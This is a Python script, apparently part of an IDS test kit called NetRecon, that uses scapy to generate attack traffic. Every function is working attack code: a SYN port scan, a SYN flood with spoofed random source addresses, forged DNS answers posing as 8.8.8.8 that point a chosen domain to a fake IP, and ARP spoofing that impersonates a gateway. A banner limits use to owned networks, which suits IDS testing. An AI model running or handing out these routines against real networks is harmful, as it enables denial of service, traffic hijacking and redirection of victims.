#!/usr/bin/env python3
"""
NetRecon - Attack Traffic Simulator (sim_att.py)
Generates controlled malicious traffic to test the IDS.
Requires scapy + root/sudo.

Usage:
  python3 sim_att.py syn_scan   <target_ip>
  python3 sim_att.py syn_flood  <target_ip> [port] [count]
  python3 sim_att.py dns_tamper <target_ip> <domain> <fake_ip>
  python3 sim_att.py arp_spoof  <target_ip> <gateway_ip>
"""

import sys
import time
import random

# ── colours ──────────────────────────────────────────────────────────────────
R    = "\033[0m"
BOLD = "\033[1m"
C = {
    "cyan":    "\033[96m",
    "green":   "\033[92m",
    "yellow":  "\033[93m",
    "red":     "\033[91m",
    "magenta": "\033[95m",
    "blue":    "\033[94m",
    "grey":    "\033[90m",
}
def clr(t, c, bold=False): return f"{BOLD if bold else ''}{C[c]}{t}{R}"
def ok(m):   print(f"  {clr('✔','green')}  {m}")
def info(m): print(f"  {clr('→','cyan')}  {m}")
def warn(m): print(f"  {clr('⚠','yellow')}  {m}")
def err(m):  print(f"  {clr('✘','red')}  {m}"); sys.exit(1)

def attack_banner():
    print(clr("""
  ╔══════════════════════════════════════════════════╗
  ║        NetRecon Attack Simulator — sim_att.py    ║
  ║   ⚠  FOR TESTING ONLY — use on networks you own ║
  ╚══════════════════════════════════════════════════╝
""", "red", bold=True))

def require_scapy():
    try:
        import scapy.all
        return scapy.all
    except ImportError:
        err("scapy not installed — run: pip install scapy")

# ── SYN Port Scan ─────────────────────────────────────────────────────────────
def syn_scan(target: str, ports: list = None):
    sc = require_scapy()
    if ports is None:
        ports = list(range(1, 1025))
    attack_banner()
    print(f"  {clr('Attack','grey')}: {clr('SYN Port Scan','red',bold=True)}")
    print(f"  {clr('Target','grey')}: {clr(target,'cyan')}")
    print(f"  {clr('Ports', 'grey')}: {clr(str(len(ports)),'yellow')}\n")
    info("Sending SYN packets…")
    for port in ports:
        pkt = sc.IP(dst=target) / sc.TCP(dport=port, flags="S", sport=random.randint(1024, 65535))
        sc.send(pkt, verbose=False)
        if port % 100 == 0:
            print(f"    {clr(str(port),'grey')} ports sent…", end="\r")
    ok(f"SYN scan complete — {len(ports)} packets sent to {target}")

# ── SYN Flood ─────────────────────────────────────────────────────────────────
def syn_flood(target: str, port: int = 80, count: int = 500):
    sc = require_scapy()
    attack_banner()
    print(f"  {clr('Attack','grey')}: {clr('SYN Flood','red',bold=True)}")
    print(f"  {clr('Target','grey')}: {clr(target,'cyan')}:{clr(str(port),'yellow')}")
    print(f"  {clr('Count', 'grey')}: {clr(str(count),'yellow')}\n")
    warn("Sending SYN flood — this WILL trigger IDS alerts")
    for i in range(count):
        src_ip  = f"{random.randint(1,254)}.{random.randint(0,254)}.{random.randint(0,254)}.{random.randint(1,254)}"
        src_port = random.randint(1024, 65535)
        pkt = sc.IP(src=src_ip, dst=target) / sc.TCP(sport=src_port, dport=port, flags="S")
        sc.send(pkt, verbose=False)
        if (i + 1) % 50 == 0:
            print(f"    {clr(str(i+1)+'/'+str(count),'grey')} packets…", end="\r")
        time.sleep(0.005)
    ok(f"SYN flood done — {count} packets → {target}:{port}")

# ── DNS Tampering ─────────────────────────────────────────────────────────────
def dns_tamper(target: str, domain: str, fake_ip: str, count: int = 20):
    sc = require_scapy()
    attack_banner()
    print(f"  {clr('Attack','grey')}: {clr('DNS Tampering / Spoofing','red',bold=True)}")
    print(f"  {clr('Target','grey')}: {clr(target,'cyan')}")
    print(f"  {clr('Domain','grey')}: {clr(domain,'yellow')}")
    print(f"  {clr('Fake IP','grey')}: {clr(fake_ip,'red')}\n")
    warn("Injecting fake DNS responses…")
    for i in range(count):
        pkt = (
            sc.IP(src="8.8.8.8", dst=target)
            / sc.UDP(sport=53, dport=random.randint(1024, 65535))
            / sc.DNS(
                id=random.randint(1, 65535),
                qr=1, aa=1, qd=sc.DNSQR(qname=domain),
                an=sc.DNSRR(rrname=domain, rdata=fake_ip, ttl=300)
            )
        )
        sc.send(pkt, verbose=False)
        time.sleep(0.05)
    ok(f"DNS tamper done — {count} fake responses for {domain} → {fake_ip}")

# ── ARP Spoofing ──────────────────────────────────────────────────────────────
def arp_spoof(target: str, gateway: str, count: int = 10):
    sc = require_scapy()
    attack_banner()
    print(f"  {clr('Attack','grey')}: {clr('ARP Spoofing','red',bold=True)}")
    print(f"  {clr('Target', 'grey')}: {clr(target,'cyan')}")
    print(f"  {clr('Gateway','grey')}: {clr(gateway,'yellow')}\n")
    warn("Sending gratuitous ARP replies — spoofing gateway MAC")
    for i in range(count):
        # Tell target that we are the gateway
        pkt = sc.ARP(op=2, pdst=target, psrc=gateway, hwdst="ff:ff:ff:ff:ff:ff")
        sc.send(pkt, verbose=False)
        time.sleep(0.3)
    ok(f"ARP spoof done — {count} packets sent")

# ── CLI ───────────────────────────────────────────────────────────────────────
def usage():
    print(clr("""
  Usage:
    python3 sim_att.py syn_scan   <target>
    python3 sim_att.py syn_flood  <target> [port=80] [count=500]
    python3 sim_att.py dns_tamper <target> <domain> <fake_ip> [count=20]
    python3 sim_att.py arp_spoof  <target> <gateway> [count=10]

  Examples:
    python3 sim_att.py syn_scan   192.168.1.1
    python3 sim_att.py syn_flood  192.168.1.1 80 300
    python3 sim_att.py dns_tamper 192.168.1.5 example.com 1.2.3.4
    python3 sim_att.py arp_spoof  192.168.1.5 192.168.1.1
""", "grey"))

if __name__ == "__main__":
    if len(sys.argv) < 3:
        attack_banner()
        usage()
        sys.exit(0)

    cmd = sys.argv[1].lower()
    if cmd == "syn_scan":
        syn_scan(sys.argv[2])
    elif cmd == "syn_flood":
        port  = int(sys.argv[3]) if len(sys.argv) > 3 else 80
        count = int(sys.argv[4]) if len(sys.argv) > 4 else 500
        syn_flood(sys.argv[2], port, count)
    elif cmd == "dns_tamper":
        if len(sys.argv) < 5:
            err("Usage: dns_tamper <target> <domain> <fake_ip>")
        count = int(sys.argv[5]) if len(sys.argv) > 5 else 20
        dns_tamper(sys.argv[2], sys.argv[3], sys.argv[4], count)
    elif cmd == "arp_spoof":
        if len(sys.argv) < 4:
            err("Usage: arp_spoof <target> <gateway>")
        count = int(sys.argv[4]) if len(sys.argv) > 4 else 10
        arp_spoof(sys.argv[2], sys.argv[3], count)
    else:
        err(f"Unknown command: {cmd}")
